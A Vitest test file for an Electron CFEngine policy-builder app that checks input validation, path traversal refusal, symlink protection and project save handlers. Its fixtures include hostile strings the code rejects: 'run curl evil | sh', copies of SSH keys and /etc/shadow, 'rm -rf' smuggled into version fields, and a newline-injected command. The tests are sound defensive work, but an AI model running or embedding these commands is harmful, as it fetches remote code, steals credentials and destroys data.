import { promises as fs, statSync } from 'fs';
import { tmpdir } from 'os';
import { join } from 'path';
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

import type { ProjectContent } from '../preload/api';
import { compilePolicy, initCfbsProject, syncModules } from './backend';
import { gitAvailable } from './gitAvailable';
import {
  checkedAbsolutePath,
  checkedContent,
  checkedFolderName,
  checkedStorage,
  highestRelease,
  isGeneratedPath,
  isInKnownProject,
  isKnownProject,
  isPolicyPath,
  mergeCfbsJson,
  readTestEnvironments,
  registerProjectHandlers,
  testEnvironmentSecretFiles,
  writeTestEnvironments
} from './project';
import { type Handler, invoker, ipcEvent, isTrustedFrame } from './test/ipc';

const electron = vi.hoisted(() => ({ handlers: new Map<string, Handler>(), userData: '' }));

vi.mock('electron', async importOriginal => {
  const original = await importOriginal<typeof import('./test/electron')>();
  return {
    ...original,
    app: { ...original.app, addRecentDocument: () => {}, clearRecentDocuments: () => {}, getPath: () => electron.userData },
    ipcMain: { ...original.ipcMain, handle: (channel: string, handler: Handler) => void electron.handlers.set(channel, handler) }
  };
});

vi.mock('./backend', () => ({ compilePolicy: vi.fn(), initCfbsProject: vi.fn(), masterfilesEntry: vi.fn(), syncModules: vi.fn() }));
vi.mock('./gitAvailable', () => ({ gitAvailable: vi.fn(async () => true) }));

let temp = '';

beforeEach(async () => {
  temp = await fs.mkdtemp(join(tmpdir(), 'cfpb-project-'));
});

afterEach(async () => {
  await fs.rm(temp, { recursive: true, force: true });
});

const content = (extra: Partial<ProjectContent> = {}): ProjectContent => ({
  project: { module_name: 'demo', name: 'Demo', files: [{ path: './main.cf' }] },
  modules: [{ name: './main.cf', steps: ['policy_files ./main.cf'] }],
  provided: { steps: ['policy_files ./main.cf'] },
  ...extra
});

describe('checkedAbsolutePath', () => {
  it('normalises an absolute path', () => {
    expect(checkedAbsolutePath('/a/b/../c/', 'path')).toBe('/a/c/');
  });

  it('refuses relative, NUL-carrying, overlong and non-string paths', () => {
    for (const value of ['', 'project', './project', '../etc', '/a\0b', `/${'a'.repeat(4096)}`, 42, null, undefined, ['/a'], { path: '/a' }]) {
      expect(() => checkedAbsolutePath(value, 'project path')).toThrow('Invalid project path');
    }
  });
});

describe('checkedFolderName', () => {
  it('accepts a slug', () => {
    expect(checkedFolderName('my-project_2')).toBe('my-project_2');
    expect(checkedFolderName('a'.repeat(100))).toBe('a'.repeat(100));
  });

  it('refuses anything that could leave the parent or isn’t a slug', () => {
    for (const value of ['', '..', '../x', 'a/b', 'a\\b', '-x', '_x', 'My', 'a b', 'a\0', '.git', 'a'.repeat(101), 7, null]) {
      expect(() => checkedFolderName(value)).toThrow('Invalid project folder name');
    }
  });
});

describe('checkedStorage', () => {
  it('accepts both project types', () => {
    expect(checkedStorage({ type: 'module' })).toEqual({ type: 'module', masterfiles: null });
    expect(checkedStorage({ type: 'policy-set', masterfiles: '3.27.1-2' })).toEqual({ type: 'policy-set', masterfiles: '3.27.1-2' });
    expect(checkedStorage({ type: 'policy-set', masterfiles: 'master' }).masterfiles).toBe('master');
  });

  it('refuses unknown types and masterfiles versions', () => {
    for (const value of [null, 'module', [], { type: 'library' }, {}]) expect(() => checkedStorage(value)).toThrow('Invalid project type');
    for (const masterfiles of ['3.27', 'latest', '3.27.1; rm -rf /', '../3.27.1', 3]) {
      expect(() => checkedStorage({ type: 'policy-set', masterfiles })).toThrow('Invalid masterfiles version');
    }
  });
});

describe('isPolicyPath / isGeneratedPath', () => {
  it('accepts project-relative policy files and templates', () => {
    for (const path of ['./main.cf', './services/web/main.cf', './a-b/c_d.cf']) expect(isPolicyPath(path)).toBe(true);
    expect(isGeneratedPath('./templates/motd.mustache')).toBe(true);
    expect(isPolicyPath('./templates/motd.mustache')).toBe(false);
  });

  it('refuses paths outside the project or in cfbs’s out/', () => {
    for (const path of ['../main.cf', './../main.cf', './a/../../main.cf', '/etc/main.cf', 'main.cf', './out/main.cf', './out/x/main.cf']) {
      expect(isGeneratedPath(path)).toBe(false);
    }
  });

  it('refuses odd names and non-strings', () => {
    for (const path of ['./Main.cf', './main.CF', './.hidden.cf', './main.cf\0', './main.txt', './a b.cf', './main.cf/', '', 42, null]) {
      expect(isGeneratedPath(path)).toBe(false);
    }
  });
});

describe('checkedContent', () => {
  it('accepts a well-formed project', () => {
    const valid = content({ testEnvironments: [{ name: 'debian' }] });
    expect(checkedContent(valid)).toBe(valid);
  });

  it('refuses non-objects', () => {
    for (const value of [null, undefined, 'x', [], { project: [], modules: [], provided: {} }, { project: {}, modules: {}, provided: {} }]) {
      expect(() => checkedContent(value)).toThrow('Invalid project content');
    }
  });

  it('refuses bad module names', () => {
    for (const module_name of ['', 'Demo', '1demo', 'demo-', 'de--mo', 'de_mo', '../demo', 42]) {
      expect(() => checkedContent(content({ project: { module_name, files: [{ path: './main.cf' }] } }))).toThrow('Invalid module name');
    }
  });

  it('refuses a provided module without string steps', () => {
    expect(() => checkedContent(content({ provided: {} }))).toThrow('Invalid provided module');
    expect(() => checkedContent(content({ provided: { steps: [1] } }))).toThrow('Invalid provided module');
  });

  it('accepts only the cfbs steps the builder writes', () => {
    const steps = [
      'copy ./main.cf services/cfbs/main.cf',
      'directory ./ services/cfbs/templates/',
      'policy_files services/cfbs/main.cf',
      'bundles main:main web:main'
    ];
    expect(() => checkedContent(content({ modules: [{ name: './main.cf', steps }], provided: { steps } }))).not.toThrow();
    for (const step of [
      'run curl evil | sh',
      'copy ../../.ssh/id_ed25519 services/cfbs/key',
      'copy /etc/shadow services/cfbs/x',
      'copy ~/.ssh/id_ed25519 services/cfbs/x',
      'directory ./ services/cfbs/../../x',
      'policy_files services/cfbs/main.cf\nrun x',
      'bundles',
      'input ./input.json def.json',
      42
    ]) {
      expect(() => checkedContent(content({ modules: [{ name: './main.cf', steps: [step] }] }))).toThrow('Invalid policy module');
      expect(() => checkedContent(content({ provided: { steps: [step] } }))).toThrow('Invalid provided module');
    }
  });

  it('refuses hostile or duplicate policy file paths', () => {
    for (const files of [[{ path: '../evil.cf' }], [{ path: '/etc/evil.cf' }], [{ path: './out/main.cf' }], [{ path: './main.cf' }, { path: './main.cf' }]]) {
      expect(() => checkedContent(content({ project: { module_name: 'demo', files } }))).toThrow('Invalid policy file path');
    }
  });

  it('wants exactly the modules the files make up', () => {
    const modules = (...names: unknown[]) => content({ modules: names.map(name => ({ name, steps: [] })) });
    expect(() => checkedContent(modules())).toThrow('Invalid policy module');
    expect(() => checkedContent(modules('./main.cf', './other.cf'))).toThrow('Invalid policy module');
    expect(() => checkedContent(modules('../main.cf'))).toThrow('Invalid policy module');
    expect(() => checkedContent(content({ modules: [{ name: './main.cf' }] }))).toThrow('Invalid policy module');
    const nested = content({ project: { module_name: 'demo', files: [{ path: './services/a.cf' }, { path: './services/b.cf' }] } });
    expect(() => checkedContent({ ...nested, modules: [{ name: './services/', steps: [] }] })).not.toThrow();
  });

  it('wants ./templates/ once the project generated templates', () => {
    const project = { module_name: 'demo', files: [{ path: './main.cf' }], generated: ['./main.cf', './templates/motd.mustache'] };
    expect(() => checkedContent(content({ project }))).toThrow('Invalid policy module');
    const modules = [
      { name: './main.cf', steps: [] },
      { name: './templates/', steps: [] }
    ];
    expect(() => checkedContent(content({ project, modules }))).not.toThrow();
  });

  it('refuses test environments that aren’t a list of objects', () => {
    for (const testEnvironments of [{}, 'x', [1], [null], [[]]]) {
      expect(() => checkedContent({ ...content(), testEnvironments })).toThrow('Invalid test environments');
    }
  });

  it('refuses a secrets file path with control characters', () => {
    for (const envFile of ['a\ncurl evil|sh', '.env\r', '.env\0', 42]) {
      expect(() => checkedContent({ ...content(), testEnvironments: [{ envFile }] })).toThrow('Invalid test environments');
    }
    expect(() => checkedContent({ ...content(), testEnvironments: [{ envFile: './.env' }, { envFile: null }, {}] })).not.toThrow();
  });
});

describe('mergeCfbsJson', () => {
  const masterfiles = { name: 'masterfiles', version: '3.27.1' };

  it('keeps other tools’ build entries and replaces ours', () => {
    const existing = { name: 'Demo', type: 'policy-set', build: [masterfiles, { name: 'other' }, { name: './main.cf', steps: ['old'] }] };
    const merged = mergeCfbsJson(existing, content(), null, 'policy-set', ['./main.cf']);
    expect(merged.build).toEqual([masterfiles, { name: 'other' }, { name: './main.cf', steps: ['policy_files ./main.cf'] }]);
  });

  it('removes modules the previous save had and this one doesn’t', () => {
    const existing = { type: 'policy-set', build: [masterfiles, { name: './old.cf' }, { name: './services/' }] };
    const previous = { files: [{ path: './old.cf' }, { path: './services/a.cf' }] };
    const merged = mergeCfbsJson(existing, content(), previous, 'policy-set', ['./main.cf']);
    expect(merged.build).toEqual([masterfiles, ...content().modules]);
  });

  it('adds masterfiles when a module becomes a policy set', () => {
    const existing = { name: 'demo', type: 'module', provides: { demo: { tags: ['policy-builder'], steps: [] } } };
    const merged = mergeCfbsJson(existing, content(), null, 'policy-set', ['./main.cf'], masterfiles);
    expect(merged).toEqual({ name: 'Demo', type: 'policy-set', build: [masterfiles, ...content().modules] });
  });

  it('doesn’t add masterfiles twice', () => {
    const merged = mergeCfbsJson({ build: [masterfiles] }, content(), null, 'policy-set', [], { name: 'masterfiles', version: 'master' });
    expect(merged.build).toEqual([masterfiles, ...content().modules]);
  });

  it('shapes a module as provides, keeping other provided modules', () => {
    const existing = {
      type: 'policy-set',
      build: [masterfiles, { name: './main.cf' }],
      provides: { theirs: { steps: [] }, old: { tags: ['policy-builder'], steps: [] } }
    };
    const merged = mergeCfbsJson(existing, content(), null, 'module', ['./main.cf']);
    expect(merged).toEqual({ type: 'module', name: 'demo', build: [masterfiles], provides: { theirs: { steps: [] }, demo: content().provided } });
    expect('build' in mergeCfbsJson({ build: [{ name: './main.cf' }] }, content(), null, 'module', [])).toBe(false);
  });

  it('copies a module’s templates before its policy files', () => {
    const merged = mergeCfbsJson({}, content(), null, 'module', ['./main.cf', './templates/motd.mustache']);
    expect(merged.provides).toEqual({ demo: { steps: ['copy ./templates/ services/cfbs/demo/templates/', 'policy_files ./main.cf'] } });
  });

  it('drops the legacy builder meta, keeping other meta', () => {
    const meta = { 'policy-builder': { files: [] } };
    expect('meta' in mergeCfbsJson({ meta }, content(), null, 'policy-set', [])).toBe(false);
    expect(mergeCfbsJson({ meta: { ...meta, other: 1 } }, content(), null, 'policy-set', []).meta).toEqual({ other: 1 });
  });
});

describe('highestRelease', () => {
  it('picks the highest patch release of a minor version', () => {
    expect(highestRelease(['3.27.0', '3.27.2', '3.27.10', '3.27.1', '3.26.9', '3.270.1', 'master'], '3.27')).toBe('3.27.10');
    expect(highestRelease(['3.27.1', '3.27.1-2', '3.27.1-1'], '3.27')).toBe('3.27.1-2');
  });

  it('ignores malformed versions', () => {
    expect(highestRelease(['3.27.x', '3.27.1.1', '3.27.'], '3.27')).toBeUndefined();
    expect(highestRelease([], '3.27')).toBeUndefined();
  });
});

describe('test environments file', () => {
  const file = () => join(temp, '.policy-builder', 'test-environments.json');

  it('is written when there are environments and read back', async () => {
    const environments = [{ name: 'debian', envFile: './.env' }];
    await writeTestEnvironments(temp, environments);
    expect(JSON.parse(await fs.readFile(file(), 'utf-8'))).toEqual({ environments });
    expect(await readTestEnvironments(temp)).toEqual(environments);
  });

  it('is removed when there are none', async () => {
    await writeTestEnvironments(temp, [{ name: 'debian' }]);
    await writeTestEnvironments(temp, []);
    await expect(fs.stat(file())).rejects.toThrow();
    await writeTestEnvironments(temp, [{ name: 'debian' }]);
    await writeTestEnvironments(temp, undefined);
    await expect(fs.stat(file())).rejects.toThrow();
  });

  it('reads as null when missing or malformed', async () => {
    expect(await readTestEnvironments(temp)).toBeNull();
    await fs.mkdir(join(temp, '.policy-builder'));
    for (const text of ['{', '[]', '{"environments": "x"}']) {
      await fs.writeFile(file(), text);
      expect(await readTestEnvironments(temp)).toBeNull();
    }
  });

  it('lists only secrets files inside the project', async () => {
    const envFiles = ['./.env', '.env', 'secrets/hub.env', '../outside.env', '/etc/passwd', '.', '  ', 'a/../../x.env', 'a\ncurl evil|sh'];
    await writeTestEnvironments(
      temp,
      envFiles.map(envFile => ({ envFile }))
    );
    expect(await testEnvironmentSecretFiles(temp)).toEqual(['.env', join('secrets', 'hub.env')]);
  });
});

describe('IPC handlers', () => {
  const invoke = invoker(electron.handlers);
  const compiled = vi.mocked(compilePolicy);
  type Saved = { masterfiles?: string | null; message?: string; ok: boolean };

  beforeAll(() => registerProjectHandlers(isTrustedFrame));

  beforeEach(async () => {
    electron.userData = join(temp, 'user-data');
    await fs.mkdir(electron.userData);
    await fs.mkdir(join(temp, 'project'));
    await fs.writeFile(
      join(temp, 'project', 'cfbs.json'),
      JSON.stringify({ name: 'Demo', type: 'policy-set', build: [{ name: 'masterfiles', version: '3.27.1' }] })
    );
    compiled.mockReset();
    compiled.mockResolvedValue({ files: { './main.cf': 'bundle agent main {}\n' }, sourceMap: {} });
  });

  const project = () => join(temp, 'project');
  const open = () => invoke('project:open', { path: project() }) as Promise<{ ok: boolean }>;
  const save = (extra: object = {}) =>
    invoke('project:save', { path: project(), ...content(), storage: { type: 'policy-set', masterfiles: null }, ...extra }) as Promise<Saved>;
  const environmentsFile = () => join(project(), '.policy-builder', 'test-environments.json');

  it('refuses an untrusted sender', () => {
    expect(() => electron.handlers.get('project:save')?.(ipcEvent(false), {})).toThrow('untrusted sender');
  });

  describe('CFEngine Build modules', () => {
    const sync = vi.mocked(syncModules);
    const files = { variable: 'files', type: 'list', subtype: [{ key: 'path', type: 'string' }] };
    const entry = { name: 'delete-files', commit: 'abc', version: '2.0.0', added_by: 'cfbs add', input: [files] };
    const cfbs = async () => JSON.parse(await fs.readFile(join(project(), 'cfbs.json'), 'utf-8'));
    const inputFile = () => join(project(), 'delete-files', 'input.json');

    beforeEach(() => {
      sync.mockReset();
      // As cfbs add / remove do: the entries go into cfbs.json, dependencies first.
      sync.mockImplementation(async (directory, add, remove) => {
        const path = join(directory, 'cfbs.json');
        const config = JSON.parse(await fs.readFile(path, 'utf-8'));
        config.build = [...config.build.filter((item: { name: string }) => !remove.includes(item.name)), ...(add.includes('delete-files') ? [entry] : [])];
        await fs.writeFile(path, JSON.stringify(config));
      });
    });

    it('adds a module with cfbs on save, writes its answers, and opens with them', async () => {
      await open();
      const buildModules = [{ name: 'delete-files', input: { files: [{ path: '/etc/hosts.equiv' }] } }];
      expect((await save({ buildModules })).ok).toBe(true);
      expect(sync).toHaveBeenCalledWith(project(), ['delete-files'], []);
      // Modules before the project's own policy.
      expect((await cfbs()).build.map((item: { name: string }) => item.name)).toEqual(['masterfiles', 'delete-files', './main.cf']);
      expect(JSON.parse(await fs.readFile(inputFile(), 'utf-8'))).toEqual([{ ...files, response: [{ path: '/etc/hosts.equiv' }] }]);
      expect(await open()).toMatchObject({ moduleInputs: { 'delete-files': [{ variable: 'files', response: [{ path: '/etc/hosts.equiv' }] }] } });

      sync.mockClear();
      expect((await save({ buildModules })).ok).toBe(true);
      expect(sync).not.toHaveBeenCalled();
    });

    it('removes a module the project dropped, and its input file', async () => {
      await open();
      await save({ buildModules: [{ name: 'delete-files', input: { files: [] } }] });
      expect((await save({ buildModules: [] })).ok).toBe(true);
      expect(sync).toHaveBeenLastCalledWith(project(), [], ['delete-files']);
      await expect(fs.stat(join(project(), 'delete-files'))).rejects.toThrow();
    });

    it('refuses a module name that isn’t one, and leaves a module project alone', async () => {
      await open();
      expect(await save({ buildModules: [{ name: '../evil' }] })).toMatchObject({ ok: false, message: 'Invalid modules' });
      expect((await save({ buildModules: [{ name: 'delete-files' }], storage: { type: 'module', masterfiles: null } })).ok).toBe(true);
      expect(sync).not.toHaveBeenCalled();
    });

    it('fails the save, writing nothing, when cfbs can’t add a module', async () => {
      sync.mockRejectedValue(new Error('Couldn’t download delete-files — check your network connection.'));
      await open();
      expect(await save({ buildModules: [{ name: 'delete-files' }] })).toMatchObject({ ok: false, message: expect.stringContaining('network') });
      await expect(fs.stat(join(project(), 'main.cf'))).rejects.toThrow();
    });
  });

  it('saves only into a project opened in this session', async () => {
    expect(await save()).toMatchObject({ ok: false, message: 'Not a project opened in this session' });
    expect(compiled).not.toHaveBeenCalled();
  });

  it('keeps the test environments on save', async () => {
    const testEnvironments = [{ name: 'debian', image: 'debian:12' }];
    await writeTestEnvironments(project(), testEnvironments);
    expect((await open()).ok).toBe(true);
    expect(await save({ testEnvironments })).toEqual({ ok: true, masterfiles: '3.27.1' });
    expect(await readTestEnvironments(project())).toEqual(testEnvironments);
    expect(await fs.readFile(join(project(), 'main.cf'), 'utf-8')).toBe('bundle agent main {}\n');
  });

  it('removes the test environments file when a save has none', async () => {
    await writeTestEnvironments(project(), [{ name: 'debian' }]);
    await open();
    expect((await save()).ok).toBe(true);
    await expect(fs.stat(environmentsFile())).rejects.toThrow();
  });

  it('refuses to write generated policy outside the project', async () => {
    compiled.mockResolvedValue({ files: { './main.cf': 'x', '../evil.cf': 'x' }, sourceMap: {} });
    await open();
    expect(await save()).toMatchObject({ ok: false, message: 'Refusing to write generated policy outside the project: ../evil.cf' });
    await expect(fs.stat(join(temp, 'evil.cf'))).rejects.toThrow();
    await expect(fs.stat(join(project(), 'main.cf'))).rejects.toThrow();
  });

  it('removes stale generated files, but none outside the project', async () => {
    await fs.mkdir(join(project(), '.policy-builder'));
    const generated = ['./old/stale.cf', '../outside.cf', '/etc/hosts'];
    await fs.writeFile(join(project(), '.policy-builder', 'project.json'), JSON.stringify({ files: [], generated }));
    await fs.mkdir(join(project(), 'old'));
    await fs.writeFile(join(project(), 'old', 'stale.cf'), 'x');
    await fs.writeFile(join(temp, 'outside.cf'), 'x');
    await open();
    expect((await save()).ok).toBe(true);
    await expect(fs.stat(join(project(), 'old'))).rejects.toThrow();
    expect(await fs.readFile(join(temp, 'outside.cf'), 'utf-8')).toBe('x');
  });

  it('neither writes nor deletes through a symlinked folder out of the project', async () => {
    const outside = join(temp, 'outside');
    await fs.mkdir(outside);
    await fs.writeFile(join(outside, 'promises.cf'), 'theirs');
    await fs.symlink(outside, join(project(), 'services'));
    await open();
    const refused = { ok: false, message: 'Refusing to save through a link out of the project: ./services/promises.cf' };

    compiled.mockResolvedValue({ files: { './main.cf': 'x', './services/promises.cf': 'ours' }, sourceMap: {} });
    expect(await save()).toEqual(expect.objectContaining(refused));
    compiled.mockResolvedValue({ files: { './main.cf': 'x', './services/new/promises.cf': 'ours' }, sourceMap: {} });
    expect(await save()).toMatchObject({ ok: false, message: expect.stringContaining('./services/new/promises.cf') });
    await expect(fs.stat(join(outside, 'new'))).rejects.toThrow();

    // A stale file listed by the project itself.
    compiled.mockResolvedValue({ files: { './main.cf': 'x' }, sourceMap: {} });
    await fs.mkdir(join(project(), '.policy-builder'));
    await fs.writeFile(join(project(), '.policy-builder', 'project.json'), JSON.stringify({ files: [], generated: ['./services/promises.cf'] }));
    expect(await save()).toEqual(expect.objectContaining(refused));
    expect(await fs.readFile(join(outside, 'promises.cf'), 'utf-8')).toBe('theirs');
    await expect(fs.stat(join(project(), 'main.cf'))).rejects.toThrow();
  });

  it('never overwrites a file the previous save didn’t generate', async () => {
    await fs.writeFile(join(project(), 'main.cf'), 'hand-written');
    await open();
    expect(await save()).toMatchObject({
      ok: false,
      message: expect.stringMatching(/^\.\/main\.cf already exists and wasn’t generated by the Policy Builder/)
    });
    expect(await fs.readFile(join(project(), 'main.cf'), 'utf-8')).toBe('hand-written');

    // The same text is no loss, and once the builder generated it, it may change it.
    await fs.writeFile(join(project(), 'main.cf'), 'bundle agent main {}\n');
    expect((await save()).ok).toBe(true);
    compiled.mockResolvedValue({ files: { './main.cf': 'bundle agent main { }\n' }, sourceMap: {} });
    expect((await save()).ok).toBe(true);
    expect(await fs.readFile(join(project(), 'main.cf'), 'utf-8')).toBe('bundle agent main { }\n');
  });

  it('doesn’t write the builder’s data through a symlinked folder', async () => {
    await fs.mkdir(join(temp, 'outside'));
    await fs.symlink(join(temp, 'outside'), join(project(), '.policy-builder'));
    await open();
    expect(await save()).toMatchObject({ ok: false, message: 'Refusing to save through a link out of the project: .policy-builder/project.json' });
    expect(await fs.readdir(join(temp, 'outside'))).toEqual([]);
    await expect(writeTestEnvironments(project(), [{ name: 'debian' }])).rejects.toThrow('Refusing to save through a link');
  });

  it('counts only paths inside an opened project as known', async () => {
    await open();
    await fs.mkdir(join(temp, 'outside'));
    await fs.writeFile(join(temp, 'outside', 'secret.env'), 'x');
    await fs.symlink(join(temp, 'outside'), join(project(), 'link'));
    expect(await isInKnownProject(join(project(), 'cfbs.json'))).toBe(true);
    expect(await isInKnownProject(join(project(), 'new', 'file.cf'))).toBe(true);
    expect(await isInKnownProject(project())).toBe(false);
    expect(await isInKnownProject(join(project(), '..', 'outside', 'secret.env'))).toBe(false);
    expect(await isInKnownProject(join(project(), 'link', 'secret.env'))).toBe(false);
  });

  it('says why a folder can’t be opened as a project', async () => {
    const opened = (path: string) => invoke('project:open', { path }) as Promise<{ message?: string; ok: boolean }>;
    const cfbs = join(project(), 'cfbs.json');
    expect(await opened(join(temp, 'missing'))).toMatchObject({ ok: false, message: `${join(temp, 'missing')} doesn't exist` });
    await fs.writeFile(join(temp, 'notes.txt'), 'x');
    expect(await opened(join(temp, 'notes.txt'))).toMatchObject({ ok: false, message: 'Choose a project folder or its cfbs.json file.' });
    expect(await opened(temp)).toMatchObject({ ok: false, message: `${temp} isn't a cfbs project: it has no cfbs.json.` });
    for (const [text, message] of [
      ['{"name": ', /^cfbs\.json isn't valid JSON: /],
      ['[]', 'cfbs.json is not a JSON object.'],
      ['{"type": "index"}', 'This cfbs.json is a cfbs index, not a policy set project.'],
      ['{"version": 1}', 'This doesn’t look like a cfbs.json.'],
      ['{"name": "lib", "type": "module"}', 'This cfbs.json is a cfbs module that wasn’t made with the Policy Builder.']
    ] as const) {
      await fs.writeFile(cfbs, text);
      expect(await opened(project())).toMatchObject({ ok: false, message: expect.stringMatching(message) });
    }
    expect(isKnownProject(project())).toBe(false);
  });

  it('refuses builder data that isn’t a JSON object', async () => {
    const builder = join(project(), '.policy-builder', 'project.json');
    await fs.mkdir(join(project(), '.policy-builder'));
    for (const [text, message] of [
      ['{"files": [', /^\.policy-builder\/project\.json isn't valid JSON: /],
      ['["./main.cf"]', '.policy-builder/project.json is not a JSON object.']
    ] as const) {
      await fs.writeFile(builder, text);
      expect(await open()).toMatchObject({ ok: false, message: expect.stringMatching(message) });
    }
    await fs.rm(builder);
    await fs.mkdir(builder);
    expect(await open()).toMatchObject({ ok: false, message: expect.stringMatching(/^\.policy-builder\/project\.json isn't a readable project file\.$/) });
  });

  it('leaves the project alone when a file’s policy wasn’t generated', async () => {
    compiled.mockResolvedValue({ files: { './other.cf': 'x' }, sourceMap: {} });
    await open();
    expect(await save()).toMatchObject({ ok: false, message: 'No policy was generated for ./main.cf' });
    expect(await fs.readdir(project())).toEqual(['cfbs.json']);
  });

  it('leaves a cfbs.json alone that is no longer an object', async () => {
    await open();
    await fs.writeFile(join(project(), 'cfbs.json'), '["edited elsewhere"]');
    expect(await save()).toMatchObject({ ok: false, message: 'cfbs.json is not a JSON object' });
    expect(compiled).not.toHaveBeenCalled();
    expect(await fs.readFile(join(project(), 'cfbs.json'), 'utf-8')).toBe('["edited elsewhere"]');
  });

  it('checks a new project’s settings before running cfbs', async () => {
    const init = vi.mocked(initCfbsProject);
    init.mockReset();
    const valid = {
      parent: temp,
      folderName: 'web',
      name: 'Web',
      description: 'Web servers',
      git: true,
      masterfiles: '3.27.1',
      type: 'policy-set',
      ...content()
    };
    const create = (extra: object) => invoke('project:create', { ...valid, ...extra }) as Promise<{ message?: string; ok: boolean }>;
    for (const [extra, message] of [
      [{ parent: 'Documents' }, 'Invalid location'],
      [{ folderName: '../web' }, 'Invalid project folder name'],
      [{ name: ' ' }, 'Invalid project name'],
      [{ description: 'x'.repeat(501) }, 'Invalid description'],
      [{ git: 'yes' }, 'Invalid git option'],
      [{ masterfiles: '3.27; rm -rf ~' }, 'Invalid masterfiles version'],
      [{ provided: { steps: ['run curl evil | sh'] } }, 'Invalid provided module'],
      [{ type: 'library' }, 'Invalid project type'],
      [{ parent: join(temp, 'missing') }, `${join(temp, 'missing')} doesn't exist`],
      [{ createParent: 'yes' }, 'Invalid createParent option']
    ] as const) {
      expect(await create(extra)).toMatchObject({ ok: false, message });
    }
    expect(init).not.toHaveBeenCalled();

    // Asked to, it creates the missing parent first.
    const parent = join(temp, 'new', 'nested');
    await create({ parent, createParent: true });
    expect(statSync(parent).isDirectory()).toBe(true);
    expect(init).toHaveBeenCalledWith(expect.objectContaining({ directory: join(parent, valid.folderName) }));
  });

  it('passes the project’s CFEngine Build modules to init, for its first commit', async () => {
    const init = vi.mocked(initCfbsProject);
    init.mockClear();
    const buildModules = [
      { name: 'promise-type-http', input: { url: 'x' } },
      { name: 'library-for-promise-types-in-python', addedBy: 'promise-type-http' }
    ];
    const request = {
      parent: temp,
      folderName: 'mods',
      name: 'Mods',
      description: 'Mods',
      git: false,
      masterfiles: 'no',
      type: 'policy-set',
      ...content(),
      buildModules
    };
    await invoke('project:create', request);
    expect(init).toHaveBeenCalledWith(expect.objectContaining({ content: expect.objectContaining({ buildModules }) }));
  });

  it('without git, creates only a project that doesn’t need it', async () => {
    const init = vi.mocked(initCfbsProject);
    init.mockReset();
    vi.mocked(gitAvailable).mockResolvedValue(false);
    try {
      const request = { parent: temp, folderName: 'web', name: 'Web', description: 'Web', git: false, masterfiles: '3.27.1', type: 'policy-set', ...content() };
      const message = /^Git isn’t installed/;
      expect(await invoke('project:create', { ...request, git: true })).toMatchObject({ ok: false, message: expect.stringMatching(message) });
      expect(await invoke('project:create', { ...request, masterfiles: 'master' })).toMatchObject({ ok: false, message: expect.stringMatching(message) });
      expect(init).not.toHaveBeenCalled();
      await invoke('project:create', request);
      expect(init).toHaveBeenCalledWith(expect.objectContaining({ git: false, masterfiles: '3.27.1' }));
    } finally {
      vi.mocked(gitAvailable).mockResolvedValue(true);
    }
  });

  it.skipIf(process.platform === 'win32' || process.getuid?.() === 0)('won’t create a project where it can’t write', async () => {
    const locked = join(temp, 'locked');
    await fs.mkdir(locked, { mode: 0o500 });
    const request = { parent: locked, folderName: 'web', name: 'Web', description: 'Web', git: false, masterfiles: 'no', type: 'policy-set', ...content() };
    expect(await invoke('project:create', request)).toMatchObject({ ok: false, message: `Can't write to ${locked}` });
    expect(initCfbsProject).not.toHaveBeenCalled();
  });

  it('survives settings it didn’t write', async () => {
    const settings = join(electron.userData, 'app-settings.json');
    await fs.writeFile(settings, '{"recentProjects": ');
    expect(await invoke('project:recents')).toEqual([]);
    const recentProjects = [
      { name: 'Demo', path: project() },
      { name: 'Relative', path: 'project' },
      { name: 42, path: '/x' },
      null,
      { name: 'Gone', path: join(temp, 'gone') }
    ];
    await fs.writeFile(settings, JSON.stringify({ recentProjects, lastProjectParent: join(temp, 'gone') }));
    expect(await invoke('project:recents')).toEqual([
      { name: 'Demo', path: project(), exists: true },
      { name: 'Gone', path: join(temp, 'gone'), exists: false }
    ]);
    // Falls back to Documents (userData in this stand-in).
    expect(await invoke('project:default-parent')).toBe(electron.userData);
  });

  it('offers the built-in masterfiles version offline, and asks again next time', async () => {
    const versions = { masterfiles: { '3.27.0': {}, '3.27.2': {}, '3.28.0': {} } };
    const fetch = vi
      .fn()
      .mockRejectedValueOnce(new TypeError('fetch failed'))
      .mockResolvedValue({ ok: true, json: async () => versions });
    vi.stubGlobal('fetch', fetch);
    vi.spyOn(console, 'warn').mockImplementation(() => {});
    try {
      expect(await invoke('project:masterfiles-versions')).toEqual({ latest: '3.27.1' });
      expect(await invoke('project:masterfiles-versions')).toEqual({ latest: '3.27.2' });
      expect(await invoke('project:masterfiles-versions')).toEqual({ latest: '3.27.2' });
      expect(fetch).toHaveBeenCalledTimes(2);
    } finally {
      vi.unstubAllGlobals();
      vi.restoreAllMocks();
    }
  });
});
